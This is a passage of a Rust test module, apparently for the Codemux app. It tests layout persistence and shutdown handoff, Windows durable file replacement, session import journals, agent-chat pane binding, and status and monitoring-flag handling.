        let (writing_tx, writing_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel();
        let debouncer = persist_debouncer();
        debouncer.schedule_pending(PendingPersist::Lazy(Box::new(move || {
            writing_tx.send(()).unwrap();
            let _ = release_rx.recv();
            earlier_snapshot.clone()
        })));
        writing_rx.recv_timeout(Duration::from_secs(10)).unwrap();

        std::thread::scope(|scope| {
            let release = release_tx;
            let store = &store;
            let finish = scope.spawn(move || {
                let result = finish_layout_persistence(store);
                drop(owner);
                result
            });

            // The writer holds the write mutex until released. Once the close
            // has sealed admission, it must still hold the layout ownership.
            let deadline = std::time::Instant::now() + Duration::from_secs(5);
            while !debouncer.closed.load(Ordering::Acquire) {
                assert!(
                    std::time::Instant::now() < deadline,
                    "layout persistence did not close"
                );
                std::thread::sleep(Duration::from_millis(5));
            }
            assert!(acquire_layout_lock()
                .unwrap_err()
                .contains("Codemux is already running"));
            release.send(()).unwrap();
            finish.join().unwrap().unwrap();
        });

        let _successor = acquire_layout_lock().unwrap();
        let final_layout = load_persisted_state().unwrap();
        assert!(final_layout
            .workspaces
            .iter()
            .any(|workspace| workspace.workspace_id == final_workspace));

        let successor_store = AppStateStore::default();
        successor_store.clear_workspaces();
        successor_store.create_empty_workspace_at_path(root.join("successor"));
        save_persisted_state(&successor_store.snapshot()).unwrap();
        let successor_bytes = fs::read(&path).unwrap();

        let late_snapshot = store.snapshot();
        debouncer.schedule_pending(PendingPersist::Lazy(Box::new(move || late_snapshot.clone())));
        assert!(debouncer.last_snapshot.lock().unwrap().is_none());
        assert_eq!(
            flush_persisted_state(&store).unwrap_err(),
            "Layout persistence is closed"
        );
        let db = crate::database::DatabaseStore::new_in_memory();
        assert_eq!(
            store.persist_local_import_layout(&db, &[]).unwrap_err(),
            "Layout persistence is closed",
        );
        assert_eq!(
            with_terminal_close_layout_lock(|| -> Result<(), String> {
                panic!("terminal close admitted after layout handoff")
            }).unwrap_err(),
            "Layout persistence is closed",
        );
        #[cfg(unix)]
        {
            let close = LayoutCloseIntent::Workspace("closed-workspace".into());
            assert_eq!(
                persist_layout_closes(&store, &db, &[close]).unwrap_err(),
                "Layout persistence is closed",
            );
            let replacement = crate::database::daemon_closes::PendingTerminalReplacement {
                workspace_id: final_workspace.0,
                old_session_id: "old-session".into(),
                replacement_id: uuid::Uuid::new_v4(),
            };
            assert_eq!(
                persist_terminal_replacements(&store, &db, &[replacement]).unwrap_err(),
                "Layout persistence is closed",
            );
        }
        assert_eq!(fs::read(path).unwrap(), successor_bytes);
    }

    #[test]
    fn local_import_windows_layout_writer_has_no_readonly_directory_flush() {
        // Static API-contract regression, runnable on Linux. This is not a
        // Windows runtime test: FlushFileBuffers requires GENERIC_WRITE and
        // opening a directory for write is not a supported substitute.
        let source = include_str!("state_impl.rs");
        // The layout writer's durable replace lives in `publish_durably`.
        let writer = source
            .split("fn publish_durably(")
            .nth(1)
            .unwrap()
            .split("fn move_no_clobber_durably(")
            .next()
            .unwrap();
        let windows = writer.split("#[cfg(windows)]").nth(1).unwrap();
        assert!(
            !windows.contains(".open(parent)"),
            "Windows cannot acknowledge durability by flushing a read-only directory"
        );
        assert!(windows.contains("MoveFileExW("));
        assert!(windows.contains("MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH"));
        assert!(windows.contains("last_os_error()"));
        assert!(windows.contains("SetFileAttributesW("), "persisted layouts must not retain tempfile's FILE_ATTRIBUTE_TEMPORARY consistency contract");
    }

    #[cfg(windows)]
    fn windows_layout_fixture_child(test: &str) -> bool {
        if std::env::var_os("CODEMUX_TEST_LAYOUT_PATH").is_some() {
            return false;
        }
        let root = tempfile::tempdir().unwrap();
        let output = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", test, "--nocapture"])
            .env("CODEMUX_TEST_LAYOUT_PATH", root.path().join("layout.json"))
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "Windows layout child: {}\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        true
    }

    #[cfg(windows)]
    #[test]
    fn local_import_windows_layout_replacement_completes_journal_and_ordinary_saves() {
        use std::os::windows::fs::MetadataExt;
        use windows_sys::Win32::Storage::FileSystem::FILE_ATTRIBUTE_TEMPORARY;
        if windows_layout_fixture_child("state::state_impl::tests::local_import_windows_layout_replacement_completes_journal_and_ordinary_saves") { return; }
        let path = persisted_layout_path().unwrap();
        for existing in [false, true] {
            let _ = fs::remove_file(&path);
            let store = AppStateStore::default();
            store.clear_workspaces();
            if existing {
                save_persisted_state(&store.snapshot()).unwrap();
            }
            let db = crate::database::DatabaseStore::new_in_memory();
            let session = crate::local_session_import::ParsedSession {
                native_id: uuid::Uuid::from_u128(42),
                source_id: "11111111-1111-4111-8111-111111111111".into(),
                provider: "claude".into(),
                cwd: path.parent().unwrap().display().to_string(),
                last_active_at: "2026-09-29T10:00:00Z".into(),
                messages: vec![("user".into(), "Synthetic".into())],
            };
            store
                .import_local_sessions(&db, &[session.clone()])
                .unwrap();
            assert_eq!(db.pending_local_imports().unwrap().len(), 1);
            store
                .persist_local_import_layout(&db, &[session.source_id])
                .unwrap();
            assert!(db.pending_local_imports().unwrap().is_empty());
            assert_eq!(load_persisted_state().unwrap().workspaces.len(), 1);
            assert_eq!(
                fs::metadata(&path).unwrap().file_attributes() & FILE_ATTRIBUTE_TEMPORARY,
                0
            );
            store.create_empty_workspace_at_path(path.parent().unwrap().join("ordinary-close"));
            flush_persisted_state(&store).unwrap();
            assert_eq!(load_persisted_state().unwrap().workspaces.len(), 2);
            let app = tauri::test::mock_app();
            app.manage(store);
            app.state::<AppStateStore>()
                .create_empty_workspace_at_path(path.parent().unwrap().join("ordinary-deferred"));
            schedule_persist_current(app.handle());
            let deadline = std::time::Instant::now() + Duration::from_secs(5);
            loop {
                if load_persisted_state().is_some_and(|s| s.workspaces.len() == 3) {
                    break;
                }
                assert!(
                    std::time::Instant::now() < deadline,
                    "deferred Windows save did not replace valid layout"
                );
                std::thread::sleep(Duration::from_millis(20));
            }
        }
    }

    #[cfg(windows)]
    #[test]
    fn local_import_windows_failed_replacement_preserves_layout_and_pending_journal() {
        use std::os::windows::fs::OpenOptionsExt;
        use windows_sys::Win32::Storage::FileSystem::{FILE_SHARE_READ, FILE_SHARE_WRITE};
        if windows_layout_fixture_child("state::state_impl::tests::local_import_windows_failed_replacement_preserves_layout_and_pending_journal") { return; }
        let store = AppStateStore::default();
        store.clear_workspaces();
        save_persisted_state(&store.snapshot()).unwrap();
        let path = persisted_layout_path().unwrap();
        let old = fs::read(&path).unwrap();
        // Real sharing violation: hold the destination without FILE_SHARE_DELETE.
        let locked = fs::OpenOptions::new()
            .read(true)
            .share_mode(FILE_SHARE_READ | FILE_SHARE_WRITE)
            .open(&path)
            .unwrap();
        let db = crate::database::DatabaseStore::new_in_memory();
        let session = crate::local_session_import::ParsedSession {
            native_id: uuid::Uuid::from_u128(42),
            source_id: "11111111-1111-4111-8111-111111111111".into(),
            provider: "claude".into(),
            cwd: path.parent().unwrap().display().to_string(),
            last_active_at: "2026-09-29T10:00:00Z".into(),
            messages: vec![("user".into(), "Synthetic".into())],
        };
        store
            .import_local_sessions(&db, &[session.clone()])
            .unwrap();
        assert!(store
            .persist_local_import_layout(&db, &[session.source_id.clone()])
            .is_err());
        assert_eq!(fs::read(&path).unwrap(), old);
        assert!(serde_json::from_slice::<AppStateSnapshot>(&old).is_ok());
        assert_eq!(db.pending_local_imports().unwrap().len(), 1);
        drop(locked);
        store
            .persist_local_import_layout(&db, &[session.source_id])
            .unwrap();
        assert!(db.pending_local_imports().unwrap().is_empty());
        assert_eq!(load_persisted_state().unwrap().workspaces.len(), 1);
    }

    #[cfg(unix)]
    #[test]
    fn local_import_paused_preimport_emit_cannot_overwrite_durable_import() {
        const CHILD: &str = "CODEMUX_TEST_STALE_EMIT_CHILD";
        if std::env::var_os(CHILD).is_none() {
            let dir = tempfile::tempdir().unwrap();
            let output = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", "state::state_impl::tests::local_import_paused_preimport_emit_cannot_overwrite_durable_import", "--nocapture"])
                .env(CHILD, "1").env("XDG_CONFIG_HOME", dir.path()).output().unwrap();
            assert!(
                output.status.success(),
                "stale emit child: {}\n{}",
                String::from_utf8_lossy(&output.stdout),
                String::from_utf8_lossy(&output.stderr)
            );
            return;
        }
        let app = tauri::test::mock_app();
        let store = AppStateStore::default();
        store.clear_workspaces();
        app.manage(store);
        let db = crate::database::DatabaseStore::new_in_memory();
        let (captured_tx, captured_rx) = std::sync::mpsc::channel();
        let (resume_tx, resume_rx) = std::sync::mpsc::channel();
        let handle = app.handle().clone();
        let emitter = std::thread::spawn(move || {
            EMIT_PERSIST_TEST_HOOK.with(|hook| {
                *hook.borrow_mut() = Some(Box::new(move || {
                    captured_tx.send(()).unwrap();
                    resume_rx.recv_timeout(Duration::from_secs(10)).unwrap();
                }))
            });
            emit_app_state(&handle);
        });
        captured_rx.recv_timeout(Duration::from_secs(10)).unwrap();
        let session = crate::local_session_import::ParsedSession {
            native_id: uuid::Uuid::from_u128(42),
            source_id: "11111111-1111-4111-8111-111111111111".into(),
            provider: "claude".into(),
            cwd: "/synthetic/project".into(),
            last_active_at: "2026-09-29T10:00:00Z".into(),
            messages: vec![("user".into(), "Synthetic prompt".into())],
        };
        let store = app.state::<AppStateStore>();
        store
            .import_local_sessions(&db, &[session.clone()])
            .unwrap();
        store
            .persist_local_import_layout(&db, &[session.source_id.clone()])
            .unwrap();
        assert!(db.pending_local_imports().unwrap().is_empty());
        assert_eq!(load_persisted_state().unwrap().workspaces.len(), 1);
        let debouncer = persist_debouncer();
        // Own the writer gate before allowing the old emit to schedule. Resolve
        // its exact queued payload through the same flush path, without timers.
        let _write_guard = debouncer.write_lock.lock().unwrap();
        resume_tx.send(()).unwrap();
        emitter.join().unwrap();
        let pending = debouncer.last_snapshot.lock().unwrap().take().unwrap();
        save_persisted_state(&pending.resolve()).unwrap();
        let saved = load_persisted_state().unwrap();
        assert_eq!(
            saved.workspaces.len(),
            1,
            "late preimport emit must not erase imported workspace"
        );
        assert!(find_agent_chat_pane_id(
            &saved.workspaces[0].surfaces[0].root,
            &session.thread_id()
        )
        .is_some());
    }
    #[cfg(unix)]
    #[test]
    fn local_import_interrupted_layout_write_preserves_old_bytes_and_pending_journal() {
        const CHILD: &str = "CODEMUX_TEST_INTERRUPTED_LAYOUT_CHILD";
        if std::env::var_os(CHILD).is_none() {
            let dir = tempfile::tempdir().unwrap();
            let output = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", "state::state_impl::tests::local_import_interrupted_layout_write_preserves_old_bytes_and_pending_journal", "--nocapture"])
                .env(CHILD, "1").env("XDG_CONFIG_HOME", dir.path()).output().unwrap();
            assert!(
                output.status.success(),
                "interrupted writer child: {}\n{}",
                String::from_utf8_lossy(&output.stdout),
                String::from_utf8_lossy(&output.stderr)
            );
            return;
        }
        let db = crate::database::DatabaseStore::new_in_memory();
        let store = AppStateStore::default();
        store.clear_workspaces();
        save_persisted_state(&store.snapshot()).unwrap();
        let path = persisted_layout_path().unwrap();
        let old = fs::read(&path).unwrap();
        let session = crate::local_session_import::ParsedSession {
            native_id: uuid::Uuid::from_u128(42),
            source_id: "11111111-1111-4111-8111-111111111111".into(),
            provider: "claude".into(),
            cwd: "/synthetic/project".into(),
            last_active_at: "2026-09-29T10:00:00Z".into(),
            messages: vec![("user".into(), "Synthetic prompt".into())],
        };
        store
            .import_local_sessions(&db, &[session.clone()])
            .unwrap();
        // Real OS short write: a regular file write is interrupted at 64 bytes.
        // Confined to this subprocess, never the test runner or shared cache.
        unsafe {
            libc::signal(libc::SIGXFSZ, libc::SIG_IGN);
            let limit = libc::rlimit {
                rlim_cur: 64,
                rlim_max: 64,
            };
            assert_eq!(libc::setrlimit(libc::RLIMIT_FSIZE, &limit), 0);
        }
        assert!(store
            .persist_local_import_layout(&db, &[session.source_id.clone()])
            .is_err());
        assert_eq!(
            db.pending_local_imports().unwrap().len(),
            1,
            "journal must stay pending"
        );
        assert_eq!(
            fs::read(&path).unwrap(),
            old,
            "failed writer must preserve exact old valid layout bytes"
        );
        let _: AppStateSnapshot = serde_json::from_slice(&fs::read(path).unwrap()).unwrap();
    }
    #[test]
    fn local_import_atomic_claim_rejects_malformed_reserved_binding() {
        use crate::agent_provider::ProviderKind;
        let store = AppStateStore::default();
        let workspace = store.snapshot().active_workspace_id;
        let pane = store
            .create_agent_chat_pane(
                &workspace.0,
                None,
                None,
                None,
                Some("local-import-synthetic".into()),
            )
            .unwrap();
        let before = serde_json::to_value(store.snapshot()).unwrap();
        let result = store.claim_agent_chat_pane(
            &pane.0,
            ProviderKind::Codex,
            "fresh-thread",
            Some("local-import-synthetic"),
        );
        assert!(
            result.is_err(),
            "malformed imported pane must not be claimed"
        );
        assert_eq!(serde_json::to_value(store.snapshot()).unwrap(), before);
    }
    #[test]
    fn claim_agent_chat_pane_rejects_a_competing_thread() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(&workspace_id.0, None, None, None, None)
            .unwrap();

        // Unbound pane: first claim wins and reports nothing replaced.
        let claim = store
            .claim_agent_chat_pane(&pane_id.0, ProviderKind::Claude, "thread-first", None)
            .expect("claim on an unbound pane should succeed");
        assert_eq!(claim.previous, (None, None));
        assert!(claim.changed);
        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((ProviderKind::Claude, "thread-first".to_string()))
        );

        // A different thread without an expectation is the bug this guards.
        let conflict = store
            .claim_agent_chat_pane(&pane_id.0, ProviderKind::Codex, "thread-second", None)
            .expect_err("a competing thread must not steal the pane");
        assert_eq!(
            conflict,
            PaneClaimConflict::PaneAlreadyBound {
                pane_id: pane_id.0.clone(),
                thread_id: "thread-first".to_string(),
                provider: Some(ProviderKind::Claude),
            }
        );
        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((ProviderKind::Claude, "thread-first".to_string()))
        );

        // Same thread: a restart of the session that already owns the pane.
        // Nothing moves, so the caller has no new binding to publish.
        let repeat = store
            .claim_agent_chat_pane(&pane_id.0, ProviderKind::Claude, "thread-first", None)
            .expect("re-claiming the same thread should be idempotent");
        assert!(!repeat.changed);

        // Explicit rebind: the caller names the thread it is replacing.
        let rebind = store
            .claim_agent_chat_pane(
                &pane_id.0,
                ProviderKind::Codex,
                "thread-second",
                Some("thread-first"),
            )
            .expect("an expected-thread rebind should succeed");
        assert_eq!(
            rebind.previous,
            (Some(ProviderKind::Claude), Some("thread-first".to_string()))
        );
        assert!(rebind.changed);
        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((ProviderKind::Codex, "thread-second".to_string()))
        );

        // Rollback after a failed provider spawn.
        assert!(store.release_agent_chat_pane_claim(
            &pane_id.0,
            ProviderKind::Codex,
            "thread-second",
            rebind.previous.clone(),
        ));
        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((ProviderKind::Claude, "thread-first".to_string()))
        );
    }

    /// A provider spawn can take long enough for another client to rebind
    /// the pane. Rolling the failed claim back unconditionally would put a
    /// dead thread on top of that live one.
    #[test]
    fn release_agent_chat_pane_claim_does_not_clobber_a_newer_binding() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(&workspace_id.0, None, None, None, None)
            .unwrap();

        let claim = store
            .claim_agent_chat_pane(&pane_id.0, ProviderKind::Claude, "thread-spawning", None)
            .expect("first claim should succeed");

        // Another client rebinds while the first provider is still starting.
        store
            .claim_agent_chat_pane(
                &pane_id.0,
                ProviderKind::Codex,
                "thread-newer",
                Some("thread-spawning"),
            )
            .expect("an expected-thread rebind should succeed");

        // The first client's spawn now fails and tries to roll back.
        assert!(!store.release_agent_chat_pane_claim(
            &pane_id.0,
            ProviderKind::Claude,
            "thread-spawning",
            claim.previous.clone(),
        ));
        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((ProviderKind::Codex, "thread-newer".to_string()))
        );

        // A closed pane is simply not rollback-able either.
        assert!(!store.release_agent_chat_pane_claim(
            "pane-gone",
            ProviderKind::Claude,
            "thread-spawning",
            claim.previous,
        ));
    }

    #[test]
    fn claim_agent_chat_pane_reports_a_missing_pane() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let conflict = store
            .claim_agent_chat_pane("pane-gone", ProviderKind::Claude, "thread-x", None)
            .expect_err("an unknown pane should not be claimable");
        assert_eq!(
            conflict,
            PaneClaimConflict::PaneNotFound {
                pane_id: "pane-gone".to_string()
            }
        );
    }

    /// Regression guard for the agent-chat sidecar leak fix.
    ///
    /// Closing a workspace must surface every bound `(provider, thread_id)`
    /// pair so the command layer can call `provider.stop_session` for
    /// each. Without this list the JSON-RPC sidecar children stayed
    /// alive and their background tokio tasks held `Arc<Session>` in a
    /// refcycle with the session's own `JoinHandle` vec, so `Drop`
    /// never fired and every closed worktree leaked one sidecar plus
    /// its task graph until the whole app was killed.
    #[test]
    fn close_workspace_result_contains_agent_chat_threads() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-agent-chat-close"),
            WorkspacePresetLayout::Single,
        );
        store.activate_workspace(&ws_id.0);

        // Bind two chat panes: one with a live session, one still unbound.
        // Only the live one should be returned for cleanup.
        let pane_a = store
            .create_agent_chat_pane(&ws_id.0, Some(ProviderKind::Claude), None, None, None)
            .unwrap();
        store.set_agent_chat_thread_id(&pane_a.0, Some("thread-live".into()));

        let _pane_unbound = store
            .create_agent_chat_pane(&ws_id.0, Some(ProviderKind::Codex), None, None, None)
            .unwrap();

        let result = store
            .close_workspace(&ws_id.0)
            .expect("close_workspace should succeed");

        assert_eq!(
            result.removed_agent_chat_threads,
            vec![(ProviderKind::Claude, "thread-live".to_string())],
            "close_workspace must surface only chat panes with bound threads",
        );
    }

    /// Regression guard mirroring the workspace-close cleanup for `close_pane`.
    /// Closing a single agent-chat pane must let the command layer reach
    /// the bound session before the pane disappears from the tree.
    #[test]
    fn agent_chat_pane_thread_returns_bound_pair() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(&ws_id.0, Some(ProviderKind::Claude), None, None, None)
            .unwrap();

        // Unbound pane returns None — nothing to tear down.
        assert_eq!(store.agent_chat_pane_thread(&pane_id.0), None);

        store.set_agent_chat_thread_id(&pane_id.0, Some("thread-zzz".into()));
        assert_eq!(
            store.agent_chat_pane_thread(&pane_id.0),
            Some((ProviderKind::Claude, "thread-zzz".to_string()))
        );

        // Unknown pane id is a clean None, not a panic.
        assert_eq!(store.agent_chat_pane_thread("does-not-exist"), None);
    }

    #[test]
    fn set_pane_status_by_thread_resolves_and_reports_changes() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();

        // Unbound pane cannot be resolved by thread id yet.
        assert!(!store.set_pane_status_by_thread("thread-1", PaneStatus::Working));
        assert!(store.snapshot().pane_statuses.is_empty());

        store.set_agent_chat_thread_id(&pane_id.0, Some("thread-1".into()));

        // First transition writes and reports "changed".
        assert!(store.set_pane_status_by_thread("thread-1", PaneStatus::Working));
        assert_eq!(
            store.snapshot().pane_statuses.get(&pane_id.0),
            Some(&PaneStatus::Working)
        );

        // Re-writing the same status is a no-op (drives the change-guard
        // that keeps the content_delta stream from spamming emits).
        assert!(!store.set_pane_status_by_thread("thread-1", PaneStatus::Working));

        // A real change writes again.
        assert!(store.set_pane_status_by_thread("thread-1", PaneStatus::Review));
        assert_eq!(
            store.snapshot().pane_statuses.get(&pane_id.0),
            Some(&PaneStatus::Review)
        );

        // Idle removes the entry (and reports the removal as a change).
        assert!(store.set_pane_status_by_thread("thread-1", PaneStatus::Idle));
        assert!(store.snapshot().pane_statuses.is_empty());
        // Removing a missing entry is not a change.
        assert!(!store.set_pane_status_by_thread("thread-1", PaneStatus::Idle));

        // Unknown thread never resolves.
        assert!(!store.set_pane_status_by_thread("does-not-exist", PaneStatus::Working));
    }

    /// The sidebar's "Done · review" checkmark is `PaneStatus::Review`, and it
    /// has to still be there tomorrow morning. Persisting it is the whole point
    /// of the filter — the map used to be cleared wholesale, so every finished
    /// workspace came back from a restart looking already-reviewed.
    #[test]
    fn review_status_survives_persistence_but_live_process_statuses_do_not() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let reviewed = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        let working = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        let prompting = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();

        let watching = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();

        store.set_pane_status(&reviewed.0, PaneStatus::Review);
        store.set_pane_status(&working.0, PaneStatus::Working);
        store.set_pane_status(&prompting.0, PaneStatus::Permission);
        store.set_pane_status(&watching.0, PaneStatus::Monitoring);

        let mut snapshot = store.snapshot();
        retain_persistable_pane_statuses(&mut snapshot);

        assert_eq!(
            snapshot.pane_statuses.get(&reviewed.0),
            Some(&PaneStatus::Review),
            "a finished agent's review checkmark must survive a restart",
        );
        // Working/Permission describe a process that is dead after the quit —
        // restoring them would render a spinner nothing is driving.
        assert_eq!(snapshot.pane_statuses.get(&working.0), None);
        assert_eq!(snapshot.pane_statuses.get(&prompting.0), None);
        // Monitoring is the same kind of claim: a background watch loop with
        // no process behind it is not monitoring anything.
        assert_eq!(snapshot.pane_statuses.get(&watching.0), None);
    }

    // ── Manual (provider-agnostic) monitoring flags ──────────────────

    #[test]
    fn a_manual_monitor_flag_reports_monitoring_and_clears_again() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();

        assert!(store.start_manual_monitor(&pane.0, Some("CI on #482".into())));
        assert_eq!(
            store.snapshot().pane_statuses.get(&pane.0),
            Some(&PaneStatus::Monitoring),
            "an idle pane with the flag reads as monitoring",
        );
        assert_eq!(
            store.snapshot().manual_monitors.get(&pane.0),
            Some(&Some("CI on #482".to_string())),
            "the reason rides along for the chat bar's title",
        );
        // Re-asserting the same reason is not a change (skips a redundant emit).
        assert!(!store.start_manual_monitor(&pane.0, Some("CI on #482".into())));

        assert!(store.stop_manual_monitor(&pane.0));
        assert!(store.snapshot().pane_statuses.get(&pane.0).is_none());
        assert!(!store.stop_manual_monitor(&pane.0), "stop is idempotent");
    }

    #[test]
    fn working_and_permission_outrank_a_manual_monitor_flag() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        store.start_manual_monitor(&pane.0, None);

        for status in [PaneStatus::Working, PaneStatus::Permission] {
            store.set_pane_status(&pane.0, status.clone());
            assert_eq!(
                store.snapshot().pane_statuses.get(&pane.0),
                Some(&status),
                "a live/blocked agent must not be masked by a monitoring badge",
            );
        }

        // A finished run underneath the flag still reads as monitoring: the
        // deliverable is done but the watch loop is the current truth.
        store.set_pane_status(&pane.0, PaneStatus::Review);
        assert_eq!(
            store.snapshot().pane_statuses.get(&pane.0),
            Some(&PaneStatus::Monitoring)
        );
        // ...and clearing the flag reveals the raw status underneath, which is
        // the reason the combination happens on read rather than on write.
        store.stop_manual_monitor(&pane.0);
        assert_eq!(
            store.snapshot().pane_statuses.get(&pane.0),
            Some(&PaneStatus::Review)
        );
    }

    #[test]
    fn manual_monitor_flags_are_never_persisted() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        store.start_manual_monitor(&pane.0, Some("watching the deploy".into()));

        let persisted = persistable_snapshot(&store.snapshot());
        assert!(persisted.manual_monitors.is_empty());
        assert!(
            persisted.pane_statuses.get(&pane.0).is_none(),
            "and the Monitoring status it produced goes with it",
        );
    }

    #[test]
    fn a_flag_whose_pane_closed_is_dropped_rather_than_trusted() {
        let store = AppStateStore::default();
        store.start_manual_monitor("pane-that-never-existed", None);
        let snapshot = store.snapshot();
        assert!(snapshot.pane_statuses.is_empty());
        assert!(snapshot.manual_monitors.is_empty());
    }

    /// The read-side guard above only cleans the *clone*. Closing or
    /// archiving a workspace removes every pane in it in one move, without
    /// ever naming them, so without the prune the flags would sit in the
    /// stored map for the rest of the process lifetime.
    ///
    /// Asserts the INNER map on purpose: `snapshot()` would hide the leak.
    #[test]
    fn closing_a_workspace_clears_its_panes_manual_monitor_flags() {
        let store = AppStateStore::default();
        let keep = store.snapshot().active_workspace_id.0.clone();
        let doomed = store.create_workspace().0;
        let doomed_pane = store
            .create_agent_chat_pane(&doomed, None, None, None, None)
            .unwrap();
        let kept_pane = store
            .create_agent_chat_pane(&keep, None, None, None, None)
            .unwrap();
        store.start_manual_monitor(&doomed_pane.0, Some("watching CI".into()));
        store.start_manual_monitor(&kept_pane.0, None);
        assert_eq!(store.inner.lock().unwrap().manual_monitors.len(), 2);

        store.close_workspace(&doomed).unwrap();

        let inner = store.inner.lock().unwrap();
        assert!(
            !inner.manual_monitors.contains_key(&doomed_pane.0),
            "the closed workspace's flag must not survive in the stored map",
        );
        assert!(
            inner.manual_monitors.contains_key(&kept_pane.0),
            "a live pane's flag is untouched",
        );
    }

    /// The single-workspace close path is a separate early return in
    /// `close_workspace`, so it gets its own coverage.
    #[test]
    fn closing_the_last_workspace_clears_its_manual_monitor_flags() {
        let store = AppStateStore::default();
        let only = store.snapshot().active_workspace_id.0.clone();
        let pane = store
            .create_agent_chat_pane(&only, None, None, None, None)
            .unwrap();
        store.start_manual_monitor(&pane.0, None);

        store.close_workspace(&only).unwrap();

        assert!(store.inner.lock().unwrap().manual_monitors.is_empty());
    }

    #[test]
    fn resolve_monitor_pane_prefers_explicit_then_active() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let chat = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();

        // An explicit, existing pane id wins outright.
        assert_eq!(
            store.resolve_monitor_pane(Some(&chat.0), None),
            Some(chat.0.clone())
        );
        // An unknown pane id falls through to the workspace's active pane
        // rather than failing — the agent's env may name a stale pane.
        let active = store.resolve_monitor_pane(Some("nope"), Some(&ws_id.0));
        assert!(active.is_some());
        // No hints at all still resolves against the active workspace.
        assert!(store.resolve_monitor_pane(None, None).is_some());
        // An unknown workspace resolves to nothing.
        assert_eq!(store.resolve_monitor_pane(None, Some("ws-nope")), None);
    }

    /// Nothing removes a status when its pane goes away, so the filter has to
    /// drop orphans itself — otherwise the map grows without bound now that it
    /// is written to disk instead of cleared.
    #[test]
    fn persisted_pane_statuses_drop_entries_whose_pane_is_gone() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        store.set_pane_status(&pane.0, PaneStatus::Review);
        store.set_pane_status("pane-that-never-existed", PaneStatus::Review);

        let mut snapshot = store.snapshot();
        retain_persistable_pane_statuses(&mut snapshot);

        assert_eq!(
            snapshot.pane_statuses.get(&pane.0),
            Some(&PaneStatus::Review)
        );
        assert_eq!(snapshot.pane_statuses.get("pane-that-never-existed"), None);
    }

    #[test]
    fn is_thread_pane_in_active_workspace_tracks_focus() {
        let store = AppStateStore::default();
        let active_ws = store.snapshot().active_workspace_id.clone();
        let active_pane = store
            .create_agent_chat_pane(&active_ws.0, None, None, None, None)
            .unwrap();
        store.set_agent_chat_thread_id(&active_pane.0, Some("thread-active".into()));

        // A second workspace that is NOT the active one.
        let other_ws = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux-thread-focus"),
            WorkspacePresetLayout::Single,
        );
        let other_pane = store
            .create_agent_chat_pane(&other_ws.0, None, None, None, None)
            .unwrap();
        store.set_agent_chat_thread_id(&other_pane.0, Some("thread-other".into()));

        // create_agent_chat_pane activates the workspace it inserts into, so
        // pin focus back to the first workspace for a deterministic check.
        store.activate_workspace(&active_ws.0);

        assert!(store.is_thread_pane_in_active_workspace("thread-active"));
        assert!(!store.is_thread_pane_in_active_workspace("thread-other"));
        assert!(!store.is_thread_pane_in_active_workspace("nope"));

        store.activate_workspace(&other_ws.0);
        assert!(!store.is_thread_pane_in_active_workspace("thread-active"));
        assert!(store.is_thread_pane_in_active_workspace("thread-other"));
    }

    #[test]
    fn notification_target_for_thread_names_its_workspace_and_pane() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        let pane = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        store.set_agent_chat_thread_id(&pane.0, Some("thread-a".into()));
        let title = workspace_by_id(&store.snapshot(), &ws_id).title.clone();

        assert_eq!(
            store.notification_target_for_thread("thread-a"),
            Some(NotificationTarget {
                workspace_id: ws_id.0.clone(),
                workspace_title: title,
                pane_id: pane.0.clone(),
                muted: false,
                in_active_workspace: true,
            })
        );
        assert_eq!(store.notification_target_for_thread("thread-b"), None);

        store.set_workspace_muted(&ws_id.0, true);
        assert!(store.notification_target_for_thread("thread-a").unwrap().muted);
    }

    #[test]
